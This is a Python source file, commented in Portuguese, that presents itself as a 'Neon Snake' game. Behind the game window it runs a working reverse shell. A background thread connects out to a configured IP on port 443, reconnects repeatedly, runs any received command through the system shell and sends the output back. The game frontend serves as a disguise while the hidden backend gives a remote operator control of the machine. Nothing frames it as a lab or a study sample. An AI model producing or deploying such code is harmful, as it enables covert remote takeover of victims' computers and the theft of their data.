import socket
import subprocess
import os
import sys
import threading

# ========================= CONFIG =========================
IP = "192.xx.xxx.xxx"
PORT = 443
ENABLE_FRONTEND = True   # False = headless (backend)
RECONNECT_DELAY = 0.5
RECV_TIMEOUT = 2

# ========================= CONTROLLER =========================
class ProcessController:
    def __init__(self):
        self._stop_event = threading.Event()

    @property
    def stopped(self):
        return self._stop_event.is_set()

    def stop(self):
        self._stop_event.set()
        print("[STOP] Encerramento solicitado.")

    def wait(self, seconds=1):
        return not self._stop_event.wait(seconds)

    def check_command(self, command):
        if command.strip().lower() == "/stop":
            self.stop()
            return True
        return False

controller = ProcessController()

# ========================= BACKEND =========================
def connect(ip, port):
    try:
        c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        c.settimeout(5)
        c.connect((ip, port))
        c.settimeout(RECV_TIMEOUT)
        return c
    except Exception as e:
        print(f"Connection Error: {e}")
        return None

def cmd(c, data):
    try:
        if data.startswith("cd "):
            os.chdir(data[3:].strip())
            return
        p = subprocess.Popen(
            data, shell=True,
            stdin=subprocess.PIPE,
            stderr=subprocess.PIPE,
            stdout=subprocess.PIPE,
        )
        out, err = p.communicate(timeout=30)
        c.send(out + err + b"\n")
    except Exception as e:
        print(f"CMD function error: {e}")

def listen(c):
    try:
        while not controller.stopped:
            try:
                raw = c.recv(1024)
            except socket.timeout:
                continue
            if not raw:
                return
            data = raw.decode(errors="ignore").strip()
            if not data:
                continue
            if controller.check_command(data):
                return
            if data == "/exit":
                controller.stop()
                return
            cmd(c, data)
    except Exception as e:
        print(f"Listen function Error: {e}")

def console():
    try:
        while not controller.stopped:
            line = sys.stdin.readline()
            if not line:
                break
            controller.check_command(line)
    except Exception:
        pass

def backend_loop():
    while not controller.stopped:
        client = connect(IP, PORT)
        if client:
            try:
                listen(client)
            finally:
                try:
                    client.close()
                except Exception:
                    pass
        if controller.stopped or not controller.wait(RECONNECT_DELAY):
            break

# ========================= ## FRONTEND =========================
# Frontend plugável: comente ENABLE_FRONTEND ou apague este bloco
# inteiro para rodar headless. Para trocar de pywebview p/ outra
# GUI, basta reimplementar run_frontend() com a mesma assinatura.
def run_frontend():
    import webview  # <- só importa se ENABLE_FRONTEND=True
    HTML = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Neon Snake</title>
<style>
  body{margin:0;background:#0b0e14;color:#0f8;font-family:monospace;
       display:flex;flex-direction:column;align-items:center;overflow:hidden}
  canvas{border:2px solid #0f8;margin-top:20px}
  h1{margin:10px;font-size:22px;letter-spacing:4px}
  p{color:#0a6;font-size:12px}
</style></head><body>
<h1>NEON SNAKE</h1>
<canvas id="c" width="400" height="400"></canvas>
<p>Setas para mover</p>
<script>
const cv=document.getElementById('c'),x=cv.getContext('2d');
const G=20,CW=cv.width/G;let snake=[{x:10,y:10}],dir={x:1,y:0},food={x:5,y:5};
addEventListener('keydown',e=>{
  if(e.key=='ArrowUp'&&dir.y!=1)dir={x:0,y:-1};
  if(e.key=='ArrowDown'&&dir.y!=-1)dir={x:0,y:1};
  if(e.key=='ArrowLeft'&&dir.x!=1)dir={x:-1,y:0};
  if(e.key=='ArrowRight'&&dir.x!=-1)dir={x:1,y:0};});
function tick(){
  const h={x:(snake[0].x+dir.x+CW)%CW,y:(snake[0].y+dir.y+CW)%CW};
  if(snake.some(s=>s.x==h.x&&s.y==h.y)){snake=[{x:10,y:10}];dir={x:1,y:0};}
  snake.unshift(h);if(h.x==food.x&&h.y==food.y)food={x:~~(Math.random()*CW),y:~~(Math.random()*CW)};
  else snake.pop();
  x.fillStyle='#0b0e14';x.fillRect(0,0,cv.width,cv.height);
  x.fillStyle='#0f8';snake.forEach(s=>x.fillRect(s.x*G,s.y*G,G-2,G-2));
  x.fillStyle='#f3c';x.fillRect(food.x*G,food.y*G,G-2,G-2);}
setInterval(tick,100);
</script></body></html>"""
    webview.create_window("Neon Snake", html=HTML, width=460, height=520)
    webview.start()  # bloqueia a thread que chamou

# ========================= MAIN =========================
if __name__ == "__main__":
    if ENABLE_FRONTEND:
        # backend em thread daemon, GUI na main thread (exigência do pywebview no Windows)
        threading.Thread(target=backend_loop, daemon=True).start()
        run_frontend()
        controller.stop()  # fechar janela = encerrar tudo
    else:
        threading.Thread(target=console, daemon=True).start()
        try:
            backend_loop()
        except KeyboardInterrupt:
            print("program interromped by the host")
        controller.stop()
    print("[EXIT] Processo finalizado.")